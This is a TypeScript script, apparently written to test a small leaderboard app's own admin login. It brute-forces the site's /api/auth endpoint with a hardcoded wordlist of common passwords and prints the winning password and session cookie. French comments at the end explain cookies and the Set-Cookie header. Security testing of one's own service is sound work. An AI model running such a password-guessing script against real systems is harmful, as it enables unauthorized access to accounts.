import { readFileSync } from "fs";
import { join } from "path";

const BASE_URL = "https://leaderboard-mouzieys.vercel.app";
const DELAY_MS = 500;
const WORDLIST = [
  "admin",
  "password",
  "mouzieys",
  "olympic",
  "123456",
  "azerty",
  "qwerty",
  "letmein",
  "welcome",
  "motdepasse",
  "mouzieys2024",
  "olympiades",
  "friends",
  "vacances",
  "sunshine",
  "ventouse",
  "football",
  "12345678",
  "123123",
  "administrator",
  "hello123",
  "summer2024",
  "1234",
  "superuser",
  "password1",
  "user2024",
];
const WORDLIST_FILE = "";

function sleep(ms: number) {
  return new Promise((resolve) => setTimeout(resolve, ms));
}

function loadWordlist(): string[] {
  if (!WORDLIST_FILE) return WORDLIST;

  const path = join(process.cwd(), WORDLIST_FILE);
  return readFileSync(path, "utf-8")
    .split("\n")
    .map((line) => line.trim())
    .filter(Boolean);
}

async function main() {
  const wordlist = loadWordlist();
  console.log(`Cible : ${BASE_URL}/api/auth`);
  console.log(`${wordlist.length} mots de passe à tester\n`);

  for (let i = 0; i < wordlist.length; i++) {
    const password = wordlist[i];

    const res = await fetch(`${BASE_URL}/api/auth`, {
      method: "POST",
      headers: { "Content-Type": "application/json" },
      body: JSON.stringify({ password }),
    });

    console.log(`[${i + 1}] ${JSON.stringify(password)} → ${res.status}`);

    if (res.ok) {
      const setCookie = res.headers.get("set-cookie") ?? "(cookie httpOnly non visible ici)";
      console.log(`\n✓ Mot de passe trouvé : ${password}`);
      console.log(`  Set-Cookie : ${setCookie}`);
      return;
    }

    if (i < wordlist.length - 1) {
      await sleep(DELAY_MS);
    }
  }

  console.log("\nAucun mot de passe trouvé dans la wordlist.");
}

main().catch((err) => {
  console.error(err);
  process.exit(1);
});

// Pour exécuter ce script, utilisez :
//   npx tsx scripts/bruteforce-test.ts




// Un cookie est un petit morceau de données que le serveur envoie au navigateur (ou au client HTTP) 
// après une requête. Le navigateur le stocke et le renvoie automatiquement à chaque requête suivante vers le même site.
// C’est comme un badge d’accès : tu te connectes une fois avec le mot de passe, le serveur te donne un badge
// et ensuite tu n’as plus besoin de retaper le mot de passe à chaque page.
// Dans ton app, après un login réussi sur /api/auth, le serveur crée un cookie nommé mouzieys_admin (auth.ts l22-30)

// Que fait la ligne 67 ?
// Elle lit l’en-tête HTTP Set-Cookie de la réponse. 
// C’est là que le serveur dit au client : « voici le cookie à enregistrer ».